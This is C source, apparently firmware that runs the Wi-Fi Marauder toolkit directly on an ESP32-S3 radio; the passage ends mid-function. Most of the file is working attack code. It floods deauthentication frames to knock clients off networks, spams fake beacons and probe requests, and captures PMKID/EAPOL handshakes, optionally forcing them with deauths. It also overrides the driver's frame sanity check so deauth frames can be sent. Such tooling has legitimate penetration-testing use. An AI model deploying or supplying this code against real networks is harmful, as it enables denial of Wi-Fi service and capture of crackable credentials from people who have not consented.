/**
 * @file wifi_marauder_native.c
 * Native Wi-Fi Marauder backend on the ESP32-S3 radio
 *
 * Speaks the text protocol of the esp32_marauder firmware on top of `esp_wifi`, so the
 * unchanged Wi-Fi Marauder app drives the board's own radio instead of a second ESP32 over a
 * UART. See docs/decisions.md 28 for scope and the Bluetooth exclusion.
 *
 * Implemented: AP scan, station discovery while sniffing, lists and selection, the SSID list,
 * deauthentication (broadcast, targeted and manual source/destination), beacon spam (AP list,
 * SSID list, random and the built-in Rickroll set), probe-request flood, raw and PMKID packet
 * capture with a pcap stream, channel set and stop. Everything else answers with a notice.
 *
 * Parsing, frame layouts and the pcap record format are in wifi_marauder_protocol.c, which is
 * built and regression-tested on the host (tools/test_marauder_protocol.py). This file owns the
 * radio and the threading only.
 */
#include "wifi_marauder_native.h"
#include "wifi_marauder_protocol.h"
#include "furi_hal_serial.h"

#include <furi.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <esp_event.h>
#include <esp_netif.h>
#include <esp_random.h>
#include <esp_system.h>
#include <esp_timer.h>
#include <nvs_flash.h>

#include "ble_nimble.h"

#define TAG "WifiMarauder"

#define MAX_APS       48
#define MAX_STATIONS  48
#define MAX_SSIDS     32
#define CMD_LINE_MAX  256
#define CMD_QUEUE_LEN 8

/* Toggle markers the app watches for to route the pcap byte stream to a file. */
#define PCAP_BEGIN      "[BUF/BEGIN]"
#define PCAP_CLOSE      "[BUF/CLOSE]"
#define DEAUTH_PER_TICK 4
#define TX_TICK_DELAY_MS 30
#define HOP_PERIOD_MS   250
#define CHANNEL_MAX     13
#define BEACON_CHANNELS 3 /* 1, 6 and 11, what a beacon flood cycles through */

typedef enum {
    OpNone,
    OpDeauth,
    OpBeacon,
    OpProbe,
    OpSniffRaw,
    OpSniffPmkid,
} MarauderOp;

typedef struct {
    bool running;
    WifiMarauderNativeOutput out_cb;
    void* out_ctx;

    FuriThread* worker;
    FuriMessageQueue* cmd_queue;
    volatile bool stop_worker;

    FuriMutex* line_mutex;
    char line[CMD_LINE_MAX];
    size_t line_len;

    esp_netif_t* netif;

    wifi_ap_record_t aps[MAX_APS];
    uint16_t ap_count;
    bool ap_selected[MAX_APS];

    uint8_t stations[MAX_STATIONS][6];
    uint16_t station_count;
    bool station_selected[MAX_STATIONS];

    char ssids[MAX_SSIDS][MARAUDER_SSID_MAX_LEN + 1];
    uint16_t ssid_count;

    MarauderOp op;
    MarauderAttack attack;
    const char* const* beacon_list; /* for Rickroll and other built-in sets */
    uint16_t beacon_list_count;
    bool pmkid_deauth;
    int fixed_channel; /* 0 = hop across the band */
    uint8_t hop_channel;
    uint32_t last_hop_tick;

    bool promiscuous;
    bool pcap_open;
} MarauderState;

static MarauderState m;

static const char* const rickroll_ssids[] = {
    "01 Never gonna give you up",
    "02 Never gonna let you down",
    "03 Never gonna run around",
    "04 and desert you",
    "05 Never gonna make you cry",
    "06 Never gonna say goodbye",
    "07 Never gonna tell a lie",
    "08 and hurt you",
};

/* Replaces the copy in libnet80211.a, which rejects deauthentication frames, see the build
 * option in components/furi_hal_tembed/CMakeLists.txt. Kept separate from the logic so that
 * the linker aliases it without touching the backend's own translation unit. */
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    UNUSED(arg);
    UNUSED(arg2);
    UNUSED(arg3);
    return 0;
}

/* ---- output helpers ---- */

static void out_raw(const void* data, size_t len) {
    if(m.out_cb && len) m.out_cb((const uint8_t*)data, len, m.out_ctx);
}

static void out_str(const char* s) {
    out_raw(s, strlen(s));
}

static void out_fmt(const char* fmt, ...) {
    char buf[160];
    va_list args;
    va_start(args, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, args);
    va_end(args);
    if(n > 0) out_raw(buf, (size_t)MIN((size_t)n, sizeof(buf) - 1));
}

/* ---- pcap stream ---- */

static void pcap_begin(void) {
    if(m.pcap_open) return;
    out_str(PCAP_BEGIN);
    uint8_t hdr[24];
    marauder_pcap_global_header(hdr);
    out_raw(hdr, sizeof(hdr));
    m.pcap_open = true;
}

static void pcap_close(void) {
    if(!m.pcap_open) return;
    m.pcap_open = false;
    out_str(PCAP_CLOSE);
}

static void pcap_record(const uint8_t* frame, uint32_t len) {
    if(!m.pcap_open || !len) return;
    const int64_t now = esp_timer_get_time();
    uint8_t rec[16];
    marauder_pcap_record_header(
        rec, (uint32_t)(now / 1000000), (uint32_t)(now % 1000000), len);
    out_raw(rec, sizeof(rec));
    out_raw(frame, len);
}

/* ---- esp_wifi lifecycle ---- */

static bool wifi_hw_start(void) {
    esp_err_t err = nvs_flash_init();
    if(err == ESP_ERR_NVS_NO_FREE_PAGES || err == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        if(nvs_flash_erase() != ESP_OK) return false;
        err = nvs_flash_init();
    }
    if(err != ESP_OK) {
        FURI_LOG_E(TAG, "NVS: %s", esp_err_to_name(err));
        return false;
    }

    int rc = esp_netif_init();
    if(rc != ESP_OK) {
        FURI_LOG_E(TAG, "esp_netif_init failed");
        return false;
    }
    const esp_err_t loop = esp_event_loop_create_default();
    if(loop != ESP_OK && loop != ESP_ERR_INVALID_STATE) {
        FURI_LOG_E(TAG, "event loop: %s", esp_err_to_name(loop));
        return false;
    }

    m.netif = esp_netif_create_default_wifi_sta();
    if(!m.netif) {
        FURI_LOG_E(TAG, "no default station netif");
        return false;
    }

    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    err = esp_wifi_init(&cfg);
    if(err != ESP_OK) goto fail_netif;
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    err = esp_wifi_set_mode(WIFI_MODE_STA);
    if(err != ESP_OK) goto fail_wifi;
    err = esp_wifi_start();
    if(err != ESP_OK) goto fail_wifi;
    esp_wifi_set_ps(WIFI_PS_NONE);
    return true;

fail_wifi:
    esp_wifi_deinit();
fail_netif:
    if(m.netif) {
        esp_netif_destroy_default_wifi(m.netif);
        m.netif = NULL;
    }
    return false;
}

static void wifi_hw_stop(void) {
    if(m.promiscuous) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
        m.promiscuous = false;
    }
    esp_wifi_stop();
    esp_wifi_deinit();
    if(m.netif) {
        esp_netif_destroy_default_wifi(m.netif);
        m.netif = NULL;
    }
}

/* ---- radio helpers ---- */

static void random_mac(uint8_t mac[6]) {
    esp_fill_random(mac, 6);
    mac[0] = (mac[0] & 0xFE) | 0x02; /* unicast, locally administered */
}

static void set_channel(uint8_t channel) {
    if(channel >= 1 && channel <= CHANNEL_MAX) {
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    }
}

/** Channels a beacon flood cycles through, unless a channel was asked for */
static uint8_t beacon_channel(uint16_t index) {
    static const uint8_t channels[BEACON_CHANNELS] = {1, 6, 11};
    if(m.attack.channel) return (uint8_t)m.attack.channel;
    return channels[index % BEACON_CHANNELS];
}

/** The channel to use when none was given: the selected APs' or hopping */
static uint8_t channel_for_index(uint16_t index, uint8_t fallback) {
    return m.attack.channel ? (uint8_t)m.attack.channel : fallback;
}

static void send_frame(const uint8_t* frame, size_t len, const char* what) {
    if(!len) {
        out_fmt("%s: frame does not fit\n", what);
        return;
    }
    const esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)len, false);
    if(err != ESP_OK) out_fmt("%s: transmit failed (%s)\n", what, esp_err_to_name(err));
}

static void send_deauth(const uint8_t* bssid, uint8_t channel) {
    set_channel(channel);
    uint8_t frame[MARAUDER_FRAME_MAX];
    const uint8_t* dst = m.attack.has_dst ? m.attack.dst : NULL;
    const uint8_t* src = m.attack.has_src ? m.attack.src : NULL;
    const size_t len = marauder_build_deauth(frame, sizeof(frame), bssid, dst, src);
    for(int i = 0; i < DEAUTH_PER_TICK; i++) send_frame(frame, len, "Deauth");
}

static void send_deauth_between(const uint8_t* src, const uint8_t* dst, uint8_t channel) {
    set_channel(channel);
    uint8_t frame[MARAUDER_FRAME_MAX];
    const size_t len = marauder_build_deauth(frame, sizeof(frame), src, dst, src);
    for(int i = 0; i < DEAUTH_PER_TICK; i++) send_frame(frame, len, "Deauth");
}

static void send_beacon(const char* ssid, uint8_t channel) {
    set_channel(channel);
    uint8_t frame[MARAUDER_FRAME_MAX];
    uint8_t src[6];
    random_mac(src);
    send_frame(
        frame, marauder_build_beacon(frame, sizeof(frame), ssid, src, channel), "Beacon");
}

static void send_probe(const char* ssid, uint8_t channel) {
    set_channel(channel);
    uint8_t frame[MARAUDER_FRAME_MAX];
    uint8_t src[6];
    random_mac(src);
    send_frame(frame, marauder_build_probe(frame, sizeof(frame), ssid, src), "Probe");
}

/* ---- packet capture ---- */

static bool frame_is_eapol(const uint8_t* f, uint32_t len) {
    /* LLC/SNAP header carrying EtherType 0x888E (EAPOL), after the 802.11 data header. */
    static const uint8_t snap_eapol[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
    if(len < 32) return false;
    for(uint32_t i = 24; i + sizeof(snap_eapol) <= len && i < 40; i++) {
        if(!memcmp(f + i, snap_eapol, sizeof(snap_eapol))) return true;
    }
    return false;
}

static bool mac_is_known_ap(const uint8_t* mac) {
    for(uint16_t i = 0; i < m.ap_count; i++) {
        if(!memcmp(m.aps[i].bssid, mac, 6)) return true;
    }
    return false;
}

static void station_record(const uint8_t* mac) {
    if(mac[0] & 0x01) return; /* broadcast or multicast */
    if(mac_is_known_ap(mac)) return;
    for(uint16_t i = 0; i < m.station_count; i++) {
        if(!memcmp(m.stations[i], mac, 6)) return;
    }
    if(m.station_count < MAX_STATIONS) {
        memcpy(m.stations[m.station_count++], mac, 6);
    }
}

static void promiscuous_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
    UNUSED(type);
    if(!m.running || !m.pcap_open) return;
    const wifi_promiscuous_pkt_t* pkt = buf;
    const uint32_t len = marauder_pcap_payload_len(pkt->rx_ctrl.sig_len, pkt->rx_ctrl.rx_state);
    if(!len) return;

    /* While sniffing raw, note the transmitter of data frames as a candidate station. */
    const uint8_t frame_type = (pkt->payload[0] >> 2) & 0x03;
    if(m.op == OpSniffRaw && frame_type == 2) station_record(pkt->payload + 10);

    if(m.op == OpSniffPmkid && !frame_is_eapol(pkt->payload, len)) return;
    pcap_record(pkt->payload, len);
}

/**
 * Promiscuous mode is needed for raw transmission too, so the callback is always registered and
 * decides for itself whether this operation captures anything. Registering a NULL one and then
 * turning the mode on is what the first version did, which the driver answers with a fault.
 */
static void promiscuous_enable(void) {
    if(m.promiscuous) return;
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL};
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(promiscuous_cb);
    esp_wifi_set_promiscuous(true);
    m.promiscuous = true;
}

static void sniff_start(MarauderOp op, bool pmkid_deauth) {
    m.op = op;
    m.pmkid_deauth = pmkid_deauth;
    promiscuous_enable();
    if(m.fixed_channel) set_channel((uint8_t)m.fixed_channel);
    m.hop_channel = m.fixed_channel ? (uint8_t)m.fixed_channel : 1;
    pcap_begin();
}

/* ---- operation control ---- */

static void op_stop(bool announce) {
    const bool was_busy = (m.op != OpNone);
    if(m.pcap_open) pcap_close();
    if(m.promiscuous) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
        m.promiscuous = false;
    }
    m.op = OpNone;
    m.beacon_list = NULL;
    m.beacon_list_count = 0;
    if(announce && was_busy) out_str("Stopped\n");
}

static void tx_tick_deauth(void) {
    const bool targeted = m.attack.has_src || m.attack.has_dst;
    if(targeted) {
        /* Manual source and destination, the "Targeted attacks" menu */
        uint8_t channel = m.attack.channel ? (uint8_t)m.attack.channel : m.hop_channel;
        if(!channel) channel = 1;
        send_deauth_between(
            m.attack.has_src ? m.attack.src : m.attack.dst,
            m.attack.has_dst ? m.attack.dst : m.attack.src,
            channel);
        return;
    }

    bool any = false;
    for(uint16_t i = 0; i < m.ap_count; i++) {
        if(m.ap_selected[i]) {
            send_deauth(m.aps[i].bssid, m.aps[i].primary);
            any = true;
        }
    }
    if(!any) {
        for(uint16_t i = 0; i < m.ap_count; i++) {
            send_deauth(m.aps[i].bssid, m.aps[i].primary);
        }
    }
}

static void tx_tick_beacon(void) {
    if(m.beacon_list) {
        for(uint16_t i = 0; i < m.beacon_list_count; i++) {
            send_beacon(m.beacon_list[i], beacon_channel(i));
        }
        return;
    }
    /* "ap list" (default) sends the SSIDs of the scanned APs, "ssid list" the SSID list */
    if(m.attack.ap_list || (!m.attack.ssid_list && !m.attack.random)) {
        for(uint16_t i = 0; i < m.ap_count; i++) {
            if(!m.aps[i].ssid[0]) continue; /* hidden, nothing to advertise */
            send_beacon((const char*)m.aps[i].ssid, beacon_channel(i));
        }
        return;
    }
    for(uint16_t i = 0; i < m.ssid_count; i++) {
        send_beacon(m.ssids[i], beacon_channel(i));
    }
}

static void tx_tick_probe(void) {
    bool any = false;
    for(uint16_t i = 0; i < m.ap_count; i++) {
        if(m.ap_selected[i]) {
            send_probe(
                (const char*)m.aps[i].ssid, channel_for_index(i, (uint8_t)m.aps[i].primary));
            any = true;
        }
    }
    if(!any) send_probe(NULL, m.hop_channel ? m.hop_channel : 1);
}

static void tx_tick(void) {
    switch(m.op) {
    case OpDeauth:
        tx_tick_deauth();
        break;
    case OpBeacon:
        tx_tick_beacon();
        break;
    case OpProbe:
        tx_tick_probe();
        break;
    default:
        break;
    }
}

static void sniff_tick(void) {
    if(m.fixed_channel) return;
    const uint32_t now = furi_get_tick();
    if(now - m.last_hop_tick < furi_ms_to_ticks(HOP_PERIOD_MS)) return;
    m.last_hop_tick = now;
    m.hop_channel = (m.hop_channel % CHANNEL_MAX) + 1;
    set_channel(m.hop_channel);
    if(m.op == OpSniffPmkid && m.pmkid_deauth) {
        for(uint16_t i = 0; i < m.ap_count; i++) {
            if(m.aps[i].primary == m.hop_channel) send_deauth(m.aps[i].bssid, m.hop_channel);
        }
    }
}

/* ---- list and selection ---- */

static const char* ap_ssid(const wifi_ap_record_t* ap) {
    return ap->ssid[0] ? (const char*)ap->ssid : "(hidden)";
}

static void do_scan_ap(void) {
    op_stop(false);

    out_str("Scanning for APs...\n");
    wifi_scan_config_t sc = {.show_hidden = true};
    if(esp_wifi_scan_start(&sc, true) != ESP_OK) {
        out_str("Scan failed\n");
        return;
    }
    uint16_t found = 0;
    esp_wifi_scan_get_ap_num(&found);
    uint16_t want = MIN(found, (uint16_t)MAX_APS);
    if(want) esp_wifi_scan_get_ap_records(&want, m.aps);
    m.ap_count = want;
    memset(m.ap_selected, 0, sizeof(m.ap_selected));

    out_fmt("Found %u APs:\n", m.ap_count);
    for(uint16_t i = 0; i < m.ap_count; i++) {
        const uint8_t* b = m.aps[i].bssid;
        out_fmt(
            "%u | %s | Ch:%d | RSSI:%d | %02X:%02X:%02X:%02X:%02X:%02X\n",
            i,
            ap_ssid(&m.aps[i]),
            m.aps[i].primary,
            m.aps[i].rssi,
            b[0],
            b[1],
            b[2],
            b[3],
            b[4],
            b[5]);
    }
    out_str("Scan done\n");
}

static void do_list_aps(void) {
    if(m.ap_count == 0) {
        out_str("No APs. Run Scan first.\n");
        return;
    }
    for(uint16_t i = 0; i < m.ap_count; i++) {
        out_fmt(
            "%u |%s %s | Ch:%d\n",
            i,
            m.ap_selected[i] ? "*" : " ",
            ap_ssid(&m.aps[i]),
            m.aps[i].primary);
    }
}

static void do_list_ssids(void) {
    if(m.ssid_count == 0) {
        out_str("SSID list empty.\n");
        return;
    }
    for(uint16_t i = 0; i < m.ssid_count; i++) {
        out_fmt("%u | %s\n", i, m.ssids[i]);
    }
}

static void do_list_stations(void) {
    if(m.station_count == 0) {
        out_str("No stations. Run a raw sniff to discover them.\n");
        return;
    }
    for(uint16_t i = 0; i < m.station_count; i++) {
        const uint8_t* s = m.stations[i];
        out_fmt(
            "%u |%s %02X:%02X:%02X:%02X:%02X:%02X\n",
            i,
            m.station_selected[i] ? "*" : " ",
            s[0],
            s[1],
            s[2],
            s[3],
            s[4],
            s[5]);
    }
}

static void do_list_unsupported(const char* args) {
    out_fmt("List '%s' is not available on this build\n", args ? args : "");
}

static void select_all(bool* selected, uint16_t count) {
    for(uint16_t i = 0; i < count; i++) selected[i] = true;
}

static void do_select(const char* args) {
    const MarauderListKind kind = marauder_list_kind(args);
    if(kind == MarauderListUnsupported) {
        out_fmt("Select '%s' is not available on this build\n", args ? args : "");
        return;
    }

    /* `select -a -f "<ssid>"` from the script stages and the filter field of the app */
    const char* filter = marauder_select_filter(args);
    if(*filter) {
        uint16_t matched = 0;
        for(uint16_t i = 0; i < m.ap_count; i++) {
            const bool hit = marauder_ssid_matches(filter, m.aps[i].ssid, sizeof(m.aps[i].ssid));
            if(kind == MarauderListAps) m.ap_selected[i] = hit;
            if(hit) matched++;
        }
        if(matched) {
            out_fmt("%u AP(s) match '%s'\n", matched, filter);
        } else {
            /* Never leave a stale selection behind: a filter that names nothing must not
             * turn the next attack into "everything in the list" */
            if(kind == MarauderListAps) memset(m.ap_selected, 0, sizeof(m.ap_selected));
            out_fmt("Nothing matches '%s' (%u APs scanned)\n", filter, m.ap_count);
        }
        return;
    }

    bool* selected = (kind == MarauderListAps) ? m.ap_selected : m.station_selected;
    const uint16_t count = (kind == MarauderListAps) ? m.ap_count : m.station_count;
    if(kind == MarauderListSsids) {
        out_str("Selecting SSIDs is not needed: the SSID list is used as a whole\n");
        return;
    }

    if(args && strstr(args, "all")) {
        select_all(selected, count);
        out_fmt("Selected all %s\n", kind == MarauderListAps ? "APs" : "stations");
        return;
    }

    uint16_t indices[MARAUDER_MAX_INDICES];
    const size_t found = marauder_parse_indices(args, indices, count);
    for(size_t i = 0; i < found; i++) selected[indices[i]] = true;
    if(found) {
        out_str("Selection updated\n");
    } else {
        out_str("No index in the command\n");
    }
}

/* ---- SSID list ---- */

static void ssid_add(const char* name) {
    if(m.ssid_count >= MAX_SSIDS) {
        out_str("SSID list is full\n");
        return;
    }
    if(!marauder_ssid_valid(name)) {
        out_str("SSID not added: empty or longer than 32 characters\n");
        return;
    }
    strncpy(m.ssids[m.ssid_count], name, MARAUDER_SSID_MAX_LEN);
    m.ssids[m.ssid_count][MARAUDER_SSID_MAX_LEN] = '\0';
    m.ssid_count++;
}

static void ssid_add_random(int count) {
    static const char charset[] = "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnpqrstuvwxyz0123456789";
    for(int c = 0; c < count && m.ssid_count < MAX_SSIDS; c++) {
        char name[11];
        for(int i = 0; i < 10; i++) {
            name[i] = charset[esp_random() % (sizeof(charset) - 1)];
        }
        name[10] = '\0';
        ssid_add(name);
    }
}

/** "ssid -r <index>": remove that entry and shift the rest down */
static void ssid_remove(const char* args) {
    uint16_t index = 0;
    if(!marauder_parse_indices(args, &index, m.ssid_count)) {
        /* Without an index the app means "start over" */
        m.ssid_count = 0;
        out_str("SSID list cleared\n");
        return;
    }
    for(uint16_t i = index; i + 1 < m.ssid_count; i++) {
        memcpy(m.ssids[i], m.ssids[i + 1], sizeof(m.ssids[i]));
    }
    m.ssid_count--;
    out_fmt("Removed SSID %u (%u left)\n", index, m.ssid_count);
}

/* ---- attacks ---- */

static void do_attack(const char* args) {
    if(!marauder_parse_attack(args, &m.attack)) {
        out_fmt("Attack '%s' not supported on this build\n", args ? args : "");
        return;
    }
    op_stop(false);

    if(m.attack.random && m.ssid_count == 0) ssid_add_random(10);

    switch(m.attack.type) {
    case MarauderAttackDeauth:
        if(m.attack.has_src || m.attack.has_dst) break; /* manual, needs no AP list */
        if(m.ap_count == 0) {
            memset(&m.attack, 0, sizeof(m.attack));
            out_str("No APs. Run Scan first.\n");
            return;
        }
        break;
    case MarauderAttackBeacon:
        if(m.attack.ap_list) {
            if(m.ap_count == 0) {
                memset(&m.attack, 0, sizeof(m.attack));
                out_str("No APs. Run Scan first.\n");
                return;
            }
        } else if(m.ssid_count == 0) {
            memset(&m.attack, 0, sizeof(m.attack));
            out_str("SSID list empty. Add SSIDs first.\n");
            return;
        }
        break;
    case MarauderAttackProbe:
        if(m.ap_count == 0) {
            memset(&m.attack, 0, sizeof(m.attack));
            out_str("No APs. Run Scan first.\n");
            return;
        }
        break;
    case MarauderAttackRickroll:
        m.beacon_list = rickroll_ssids;
        m.beacon_list_count = COUNT_OF(rickroll_ssids);
        break;
    default:
        out_str("Attack not supported on this build\n");
        return;
    }

    promiscuous_enable();
    switch(m.attack.type) {
    case MarauderAttackDeauth:
        m.op = OpDeauth;
        out_str("Deauthenticating... (BACK to stop)\n");
        break;
    case MarauderAttackRickroll:
        m.op = OpBeacon;
        out_str("Rickroll beacon spam... (BACK to stop)\n");
        break;
    case MarauderAttackBeacon:
        m.op = OpBeacon;
        out_fmt(
            "Beacon spam from the %s... (BACK to stop)\n",
            m.attack.ap_list ? "AP list" : "SSID list");
        break;
    default:
        m.op = OpProbe;
        out_str("Probe flood... (BACK to stop)\n");
        break;
    }
}

/* ---- command dispatch ---- */

/** Commands the app offers that cannot work here, answered with a reason */
static bool reply_unimplemented(const char* cmd) {
    static const struct {
        const char* cmd;
        const char* reply;
    } notices[] = {
        {"help", "Marauder companion, native backend on the ESP32-S3 radio\n"},
        {"info", "Momentum T-Embed native Marauder backend\n"},
        {"version", "Momentum T-Embed native Marauder backend\n"},
        {"settings", "Settings are fixed in this build\n"},
        {"ls", "File commands belong to the Flipper, not to the radio\n"},
        {"pingscan", "Ping scan needs a Wi-Fi connection, not available\n"},
        {"arpscan", "ARP scan needs a Wi-Fi connection, not available\n"},
        {"portscan", "Port scan needs a Wi-Fi connection, not available\n"},
        {"sigmon", "Signal monitor is not implemented, use Scan\n"},
        {"wardrive", "GPS wardriving is not available on this build\n"},
        {"gps", "GPS is not available on this build\n"},
        {"gpsdata", "GPS is not available on this build\n"},
        {"gpspoi", "GPS is not available on this build\n"},
        {"spoofat", "Airtag spoofing is not available on this build\n"},
        {"mactrack", "MAC tracking is not implemented\n"},
        {"packetcount", "Packet counting is not implemented\n"},
        {"karma", "Karma is not implemented\n"},
        {"sniffbeacon", "Sniffing beacons is not implemented, use sniffraw\n"},
        {"sniffdeauth", "Sniffing deauth is not implemented, use sniffraw\n"},
        {"sniffprobe", "Sniffing probes is not implemented, use sniffraw\n"},
        {"sniffesp", "ESP sniffing is not implemented\n"},
        {"sniffpwn", "Pwnagotchi sniffing is not implemented\n"},
        {"sniffbt", "Bluetooth sniffing is not available on this build\n"},
        {"sniffskim", "Skimmer sniffing is not implemented\n"},
        {"sniffpinescan", "Pineapple scan is not implemented\n"},
        {"sniffmultissid", "Multi-SSID sniffing is not implemented\n"},
        {"sniffsae", "SAE sniffing is not implemented\n"},
        {"blespam", "BLE spam is not available on this build\n"},
        {"btwardrive", "BLE wardriving is not available on this build\n"},
        {"evilportal", "The evil portal is not available on this build\n"},
        {"join", "Joining a network is not implemented\n"},
        {"led", "The LED ring is not driven by the radio here\n"},
        {"randapmac", "MAC spoofing is not implemented\n"},
        {"randstamac", "MAC spoofing is not implemented\n"},
        {"cloneapmac", "MAC spoofing is not implemented\n"},
        {"clonestamac", "MAC spoofing is not implemented\n"},
        {"scansta", "Station scan needs a connection, use sniffraw and list -c\n"},
        {"update", "There is nothing to update on the radio of this board\n"},
    };
    for(size_t i = 0; i < COUNT_OF(notices); i++) {
        const size_t len = strlen(notices[i].cmd);
        if(!strncmp(cmd, notices[i].cmd, len) && (cmd[len] == '\0' || cmd[len] == ' ')) {
            out_str(notices[i].reply);
            return true;
        }
    }
    return false;
}

static void handle_channel(const char* args) {
    if(args && strstr(args, "-s")) {
        uint16_t channel = 0;
        if(!marauder_parse_indices(args, &channel, CHANNEL_MAX + 1) || channel == 0) {
            out_fmt("Channel has to be 1 to %d\n", CHANNEL_MAX);
            return;
        }
        m.fixed_channel = channel;
        set_channel((uint8_t)channel);
        out_fmt("Channel set to %u\n", channel);
    } else {
        uint8_t channel = 0;
        wifi_second_chan_t second;
        esp_wifi_get_channel(&channel, &second);
        out_fmt("Channel: %d\n", channel);
    }
}

static void handle_ssid(const char* args) {
    if(!args) {
        do_list_ssids();
        return;
    }
    /* "-a -g" generates, "-a -n <name>" adds, "-r <index>" removes; the app also sends a
     * bare "-g <n>" and "-n <name>" from its own text input. */
    if(strstr(args, "-g")) {
        const char* g = strstr(args, "-g");
        int count = atoi(g + 2);
        if(count <= 0) count = 1;
        if(count > MAX_SSIDS) count = MAX_SSIDS;
        ssid_add_random(count);
        out_fmt("Added random SSIDs (%u total)\n", m.ssid_count);
    } else if(strstr(args, "-r")) {
        ssid_remove(strstr(args, "-r") + 2);
    } else if(strstr(args, "-n")) {
        const char* name = strstr(args, "-n") + 2;
        while(*name == ' ') name++;
        ssid_add(name);
        out_fmt("SSID list has %u entries\n", m.ssid_count);
    } else {
        out_fmt("ssid: '%s' not understood\n", args);
    }
}

static void handle_clearlist(const char* args) {
    const MarauderListKind kind = marauder_list_kind(args);
    switch(kind) {
    case MarauderListSsids:
        m.ssid_count = 0;
        out_str("SSID list cleared\n");
        break;
    case MarauderListStations:
        m.station_count = 0;
        memset(m.station_selected, 0, sizeof(m.station_selected));
        out_str("Station list cleared\n");
        break;
    case MarauderListAps:
        m.ap_count = 0;
        memset(m.ap_selected, 0, sizeof(m.ap_selected));
        out_str("AP list cleared\n");
        break;
    default:
        out_fmt("clearlist '%s' not supported\n", args ? args : "");
        break;
    }
}

static void handle_command(const char* cmd) {
    while(*cmd == ' ') cmd++;
    if(!*cmd) return;

    const char* args = strchr(cmd, ' ');
    if(args) args++;

    if(!strncmp(cmd, "stopscan", 8) || !strcmp(cmd, "stop")) {
        /* "-f" asks for the radio to go down as well, and it does when the app closes */
        op_stop(true);
    } else if(!strncmp(cmd, "scanap", 6) || !strncmp(cmd, "scanall", 7)) {
        do_scan_ap();
    } else if(!strncmp(cmd, "list", 4)) {
        switch(marauder_list_kind(args)) {
        case MarauderListAps:
            do_list_aps();
            break;
        case MarauderListSsids:
            do_list_ssids();
            break;
        case MarauderListStations:
            do_list_stations();
            break;
        default:
            do_list_unsupported(args);
            break;
        }
    } else if(!strncmp(cmd, "select", 6)) {
        do_select(args);
    } else if(!strncmp(cmd, "ssid", 4)) {
        handle_ssid(args);
    } else if(!strncmp(cmd, "clearlist", 9)) {
        handle_clearlist(args);
    } else if(!strncmp(cmd, "channel", 7)) {
        handle_channel(args);
    } else if(!strncmp(cmd, "attack", 6)) {
        do_attack(args);
    } else if(!strncmp(cmd, "sniffraw", 8)) {
        op_stop(false);
        m.fixed_channel = marauder_parse_channel(args);
        out_str("Sniffing raw packets... (BACK to stop)\n");
        sniff_start(OpSniffRaw, false);
    } else if(!strncmp(cmd, "sniffpmkid", 10)) {
        op_stop(false);
        m.fixed_channel = marauder_parse_channel(args);
        const bool dauth = args && strstr(args, "-d");
        out_str("Sniffing for PMKID/EAPOL... (BACK to stop)\n");
        sniff_start(OpSniffPmkid, dauth);
    } else if(!strncmp(cmd, "reboot", 6)) {
        /* On the Flipper this reboots the external ESP. Here the radio is part of the device,
         * so only the Wi-Fi stack is restarted; the device itself stays up. */
        op_stop(false);
        out_str("Radio restarted, the device keeps running\n");
        wifi_hw_stop();
        if(!wifi_hw_start()) out_str("Radio could not be restarted\n");
    } else if(!reply_unimplemented(cmd)) {
        out_fmt("Unknown command: %s\n", cmd);
    }
}

/* ---- worker ---- */

static int32_t worker_thread(void* context) {
    UNUSED(context);
    char line[CMD_LINE_MAX];

    while(!m.stop_worker) {
        const bool tx_active = (m.op == OpDeauth || m.op == OpBeacon || m.op == OpProbe);
        const bool sniff_active = (m.op == OpSniffRaw || m.op == OpSniffPmkid);
        const uint32_t wait = tx_active ? 0 :
                              (sniff_active ? furi_ms_to_ticks(HOP_PERIOD_MS) :
                                              FuriWaitForever);

        if(furi_message_queue_get(m.cmd_queue, line, wait) == FuriStatusOk) {
            handle_command(line);
        }
        if(m.stop_worker) break;

        if(m.op == OpDeauth || m.op == OpBeacon || m.op == OpProbe) {
            tx_tick();
            furi_delay_ms(TX_TICK_DELAY_MS);
        } else if(m.op == OpSniffRaw || m.op == OpSniffPmkid) {
            sniff_tick();
        }
    }

    op_stop(false);
    return 0;
}

/* ---- public API ---- */

bool wifi_marauder_native_start(WifiMarauderNativeOutput out_cb, void* out_context) {
    furi_check(out_cb);
    if(m.running) return false;
    if(ble_nimble_is_running()) {
        FURI_LOG_W(TAG, "BLE radio is active, refusing to start Wi-Fi");
        return false;
    }

    memset(&m, 0, sizeof(m));
    m.out_cb = out_cb;
    m.out_ctx = out_context;
    m.op = OpNone;

    const bool hw = wifi_hw_start();
    if(!hw) {
        FURI_LOG_E(TAG, "esp_wifi failed to start");
        m.out_cb = NULL;
        return false;
    }

    m.line_mutex = furi_mutex_alloc(FuriMutexTypeNormal);
    m.cmd_queue = furi_message_queue_alloc(CMD_QUEUE_LEN, CMD_LINE_MAX);
    m.stop_worker = false;
    /* The first version asked for 6144, which is 13 KB with the port's stack rule, and that no
     * longer fits in internal RAM once esp_wifi_init has taken its share. On the board the
     * worker only needs around 1.2 KB of its 12 KB, so 4096 is roomy. */
    m.worker = furi_thread_alloc_ex("WifiMarauderNative", 4096, worker_thread, NULL);
    m.running = true;
    furi_thread_start(m.worker);

    FURI_LOG_I(TAG, "Native Marauder backend started");
    return true;
}

void wifi_marauder_native_stop(void) {
    if(!m.running) return;

    m.stop_worker = true;
    /* Unblock the worker if it is waiting on the queue. */
    char empty[CMD_LINE_MAX] = {0};
    furi_message_queue_put(m.cmd_queue, empty, 0);
    furi_thread_join(m.worker);
    furi_thread_free(m.worker);
